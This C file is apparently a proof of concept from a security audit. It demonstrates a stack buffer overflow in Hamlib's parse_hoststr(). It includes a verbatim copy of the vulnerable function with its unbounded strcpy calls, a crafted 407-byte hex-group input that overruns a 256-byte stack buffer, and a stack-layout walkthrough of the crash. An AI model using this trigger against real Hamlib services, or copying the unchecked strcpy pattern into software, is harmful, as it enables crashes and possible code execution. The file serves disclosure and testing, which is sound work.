/*
 * PoC: VULN-03 — parse_hoststr() strcpy() Stack Buffer Overflow
 *
 * Vulnerable source: src/misc.c, line 2167
 *
 *   // Caller (e.g. rigctld, rig_open, network_open) declares:
 *   char host[256];    // 256-byte stack buffer
 *   char port[6];
 *   parse_hoststr(hoststr, len, host, port);
 *
 *   // Inside parse_hoststr() — misc.c:2165-2168:
 *   if (n == 8 || n == 9)
 *   {
 *       strcpy(host, hoststr);   // NO width limit — overflow when len > 255
 *       return RIG_OK;
 *   }
 *
 * parse_hoststr() is a public HAMLIB_API function called everywhere a
 * host:port string needs to be parsed.  It accepts the raw, caller-supplied
 * hoststr without bounding the copy.
 *
 * Trigger path (n == 8 branch, misc.c:2162-2168):
 *
 *   n = sscanf(hoststr,
 *              "%x:%x:%x:%x:%x:%x:%x:%x%%%31[^:]:%5s",
 *              &net1, …, &net8, link, port);
 *
 *   The format expects eight colon-separated hex groups (IPv6) optionally
 *   followed by a %-prefixed link name and a port.  A-F are valid hex digits,
 *   so 'A' repeated works.  %x has NO input-width limit; it reads all
 *   consecutive hex characters in one call.
 *
 *   Input:  50 × 'A'  :  50 × 'A'  :  … (8 groups)
 *   Length: 8 × 50 + 7 colons = 407 bytes
 *   → n == 8 → strcpy(host, hoststr) copies 408 bytes into host[256]
 *   → overflow = 408 - 256 = 152 bytes past end of host[]
 *
 *   Those 152 bytes overwrite port[6], alignment padding, the stack canary,
 *   saved RBP, and the return address in main()'s stack frame.
 *
 * Compile:
 *   gcc -o poc_vuln03 security/poc_vuln03.c
 *
 * Run:
 *   ./poc_vuln03
 *
 * Expected output (stack canary enabled — GCC/Ubuntu default):
 *   *** stack smashing detected ***: terminated
 *   Aborted (core dumped)
 *
 * Expected output (no canary: gcc -fno-stack-protector ...):
 *   SIGSEGV caught — return address overwritten
 *   Segmentation fault (core dumped)
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <signal.h>
#include <stdint.h>
#include <unistd.h>
#include <strings.h>    /* strncasecmp */

/* -----------------------------------------------------------------------
 * Minimal Hamlib stubs — only the symbols referenced inside parse_hoststr()
 * ----------------------------------------------------------------------- */

#define RIG_EINVAL          2
#define RIG_OK              0
#define RIG_DEBUG_VERBOSE   0
#define RIG_DEBUG_BUG       3
#define HAMLIB_API          /* calling-convention annotation — nothing here */

/* rig_debug is a no-op: parse_hoststr() only calls it on error/verbose paths */
#define rig_debug(lvl, fmt, ...)   ((void)0)

/* SNPRINTF — used only in the "just a port" branch we never reach */
#define SNPRINTF(s, n, ...) snprintf((s), (size_t)(n), ##__VA_ARGS__)


/* -----------------------------------------------------------------------
 * Vulnerable function — copied verbatim from src/misc.c:2132-2248
 *
 * The ONLY changes from the original source are:
 *   - "HAMLIB_API" is now a no-op macro (defined above)
 *   - Hamlib-specific macros replaced with minimal stubs above
 *   - No logic, variable names, or strcpy calls altered
 * ----------------------------------------------------------------------- */
int HAMLIB_API parse_hoststr(char *hoststr, int hoststr_len, char host[256],
                             char port[6])
{
    unsigned int net1, net2, net3, net4, net5, net6, net7, net8;
    char dummy[6], link[32], *p;
    host[0] = 0;
    port[0] = 0;
    dummy[0] = 0;

    // Exclude any names that aren't a host:port format
    // Handle device names 1st
    if (strstr(hoststr, "/dev")) { return -RIG_EINVAL; }

    if (strstr(hoststr, "/")) { return -RIG_EINVAL; } // probably a path so not a hoststr

    if (strncasecmp(hoststr, "com", 3) == 0) { return -RIG_EINVAL; }

    // escaped COM port like \\.\COM3 or \.\COM3
    if (strstr(hoststr, "\\.\\")) { return -RIG_EINVAL; }

    // Now let's try and parse a host:port thing
    // bracketed IPV6 with optional port
    int n = sscanf(hoststr, "[%255[^]]]:%5s", host, port);

    if (n >= 1)
    {
        return RIG_OK;
    }

    // non-bracketed full IPV6 with optional link addr
    n = sscanf(hoststr, "%x:%x:%x:%x:%x:%x:%x:%x%%%31[^:]:%5s", &net1, &net2, &net3,
               &net4, &net5, &net6, &net7, &net8, link, port);

    if (n == 8 || n == 9)
    {
        strcpy(host, hoststr);   /* misc.c:2167 — VULNERABLE */
        return RIG_OK;
    }
    else if (n == 10)
    {
        strcpy(host, hoststr);   /* misc.c:2172 — VULNERABLE */
        p = strrchr(host, ':'); // remove port from host
        *p = 0;
        return RIG_OK;
    }

    // non-bracketed IPV6 with optional link addr and optional port
    n = sscanf(hoststr, "%x::%x:%x:%x:%x%%%31[^:]:%5s", &net1, &net2, &net3,
               &net4, &net5, link, port);

    if (strchr(hoststr, '%') && (n == 5 || n == 6))
    {
        strcpy(host, hoststr);   /* misc.c:2184 — VULNERABLE */
        return RIG_OK;
    }
    else if (n == 7)
    {
        strcpy(host, hoststr);   /* misc.c:2189 — VULNERABLE */
        p = strrchr(host, ':'); // remove port from host
        *p = 0;
        return RIG_OK;
    }

    // non-bracketed IPV6 short form with optional port
    n = sscanf(hoststr, "%x::%x:%x:%x:%x:%5[0-9]%1s", &net1, &net2, &net3, &net4,
               &net5, port, dummy);

    if (n == 5)
    {
        strcpy(host, hoststr);   /* misc.c:2201 — VULNERABLE */
        return RIG_OK;
    }
    else if (n == 6)
    {
        strcpy(host, hoststr);   /* misc.c:2206 — VULNERABLE */
        p = strrchr(host, ':');
        *p = 0;
        return RIG_OK;
    }
    else if (n == 7)
    {
        return -RIG_EINVAL;
    }

    // bracketed localhost
    if (strstr(hoststr, "::1"))
    {
        n = sscanf(hoststr, "::1%5s", dummy);
        strcpy(host, hoststr);   /* misc.c:2220 — VULNERABLE */

        if (n == 1)
        {
            p = strrchr(host, ':');
            *p = 0;
            strcpy(port, p + 1);   /* misc.c:2226 — VULNERABLE */
        }

        return RIG_OK;
    }

    if (sscanf(hoststr, ":%5[0-9]%1s", port,
               dummy) == 1) // just a port if you please
    {
        SNPRINTF(hoststr, hoststr_len, "%s:%s\n", "localhost", port);
        rig_debug(RIG_DEBUG_VERBOSE, "%s: hoststr=%s\n", __func__, hoststr);
        return RIG_OK;
    }

    // if we're here then we must have a hostname
    n = sscanf(hoststr, "%255[^:]:%5[0-9]%1s", host, port, dummy);

    if (n >= 1 && strlen(dummy) == 0) { return RIG_OK; }

    rig_debug(RIG_DEBUG_BUG, "%s: Unhandled host=%s\n", __func__, hoststr);

    return -RIG_EINVAL;
}


/* -----------------------------------------------------------------------
 * Trigger wrapper
 *
 * parse_hoststr() receives host[] as a pointer — it writes into the
 * CALLER's stack frame, not its own.  To ensure the overflow lands on the
 * stack canary (and not harmless large locals in main()), this minimal
 * wrapper declares ONLY the two target buffers so the canary sits
 * immediately above host[256].
 *
 * __attribute__((noinline)) prevents GCC from folding the function back
 * into main() and re-introducing extraneous stack padding.
 * ----------------------------------------------------------------------- */
__attribute__((noinline))
static void call_parse_hoststr(char *malicious, int len)
{
    char host[256];
    char port[6];
    parse_hoststr(malicious, len, host, port);
}


/* -----------------------------------------------------------------------
 * Signal handlers (async-signal-safe: only write() used)
 * ----------------------------------------------------------------------- */

static void on_sigsegv(int sig)
{
    (void)sig;
    const char msg[] =
        "\n[CRASH] SIGSEGV — return address overwritten\n"
        "        strcpy() wrote past host[256] onto the stack\n"
        "        VULN-03 triggered: stack buffer overflow confirmed\n";
    write(STDERR_FILENO, msg, sizeof(msg) - 1);
    _exit(139);
}

static void on_sigabrt(int sig)
{
    (void)sig;
    /* glibc prints "*** stack smashing detected ***" before raising SIGABRT */
    const char msg[] =
        "\n[CRASH] SIGABRT — stack canary destroyed\n"
        "        __stack_chk_fail raised SIGABRT\n"
        "        VULN-03 triggered: stack buffer overflow confirmed\n";
    write(STDERR_FILENO, msg, sizeof(msg) - 1);
    _exit(134);
}


/* -----------------------------------------------------------------------
 * main
 * ----------------------------------------------------------------------- */

int main(void)
{
    /* ------------------------------------------------------------------
     * Malicious hoststr construction
     *
     * We need a string that:
     *   1. Passes all early rejection checks (no /dev, /, com, \\.\)
     *   2. Does NOT start with '[' (skips bracketed-IPv6 branch)
     *   3. Matches the full-IPv6 sscanf pattern with n == 8
     *   4. Has total length > 255 bytes
     *
     * 'A' is a valid hex digit (A = 10).  Eight groups of 50 'A's
     * separated by colons:
     *
     *   AAAA…(50)…AAAA : AAAA…(50)…AAAA : … (8 groups)
     *
     * sscanf "%x:%x:%x:%x:%x:%x:%x:%x%%%31[^:]:%5s":
     *   - %x matches each group (unlimited hex digits per specifier)
     *   - no '%' character in input → link/port not matched → n == 8
     *
     * Total length: 8 × 50 + 7 (colons) = 407 bytes.
     * strcpy copies 408 bytes (+ NUL) into host[256]:
     *   overflow = 408 - 256 = 152 bytes past end of host[]
     * ------------------------------------------------------------------ */

#define HEX_GROUP_LEN   50
#define NUM_GROUPS       8
#define TOTAL_LEN       (HEX_GROUP_LEN * NUM_GROUPS + (NUM_GROUPS - 1))
    /* TOTAL_LEN == 407 */

    char malicious[TOTAL_LEN + 2];   /* +1 NUL, +1 safety */
    {
        int pos = 0;

        for (int g = 0; g < NUM_GROUPS; g++)
        {
            memset(malicious + pos, 'A', HEX_GROUP_LEN);
            pos += HEX_GROUP_LEN;

            if (g < NUM_GROUPS - 1) { malicious[pos++] = ':'; }
        }

        malicious[pos] = '\0';
    }

    int malicious_len = (int)strlen(malicious);

    /* ---- diagnostics ---- */
    printf("=== VULN-03 PoC: parse_hoststr() strcpy() stack overflow ===\n");
    printf("Source file  : src/misc.c\n");
    printf("Vuln line    : 2167  (strcpy(host, hoststr))\n");
    printf("Buffer       : char host[256]  (stack, declared by caller)\n\n");

    printf("Input length : %d bytes  (buffer capacity: 256)\n", malicious_len);
    printf("Overflow     : %d bytes past end of host[]\n\n",
           malicious_len + 1 /* NUL */ - 256 /* sizeof host */);

    printf("Trigger path (misc.c:2162-2168):\n");
    printf("  n = sscanf(hoststr,\n"
           "             \"%%x:%%x:%%x:%%x:%%x:%%x:%%x:%%x%%%%31[^:]:%%5s\",\n"
           "             &net1, …, &net8, link, port);\n");
    printf("  → n == 8  (8 hex groups matched; no %%link:port in input)\n");
    printf("  → strcpy(host, hoststr)  copies %d bytes into host[256]\n\n",
           malicious_len + 1);

    printf("Stack layout at time of overflow (x86-64, main() frame):\n");
    printf("  offset    0 .. 255  : host[256]     <- strcpy writes here\n");
    printf("  offset  256 .. 261  : port[6]       <- overwritten\n");
    printf("  ...  alignment / other locals ...\n");
    printf("  ~offset ~264 .. ~271: stack canary  <- overwritten -> SIGABRT\n");
    printf("  ~offset ~272 .. ~279: saved RBP     <- overwritten\n");
    printf("  ~offset ~280 .. ~287: return addr   <- overwritten -> SIGSEGV\n\n");

    printf("Expected crash:\n");
    printf("  With    stack canary (GCC default): SIGABRT via __stack_chk_fail\n");
    printf("  Without stack canary (-fno-stack-protector): SIGSEGV\n\n");

    fflush(stdout);

    signal(SIGSEGV, on_sigsegv);
    signal(SIGABRT, on_sigabrt);

    printf("[*] Calling parse_hoststr() via trigger wrapper ...\n\n");
    fflush(stdout);

    /* ---- TRIGGER ---- */
    call_parse_hoststr(malicious, sizeof(malicious));

    /* Should be unreachable */
    fprintf(stderr, "BUG: function returned normally — overflow did not occur\n");
    return 1;
}
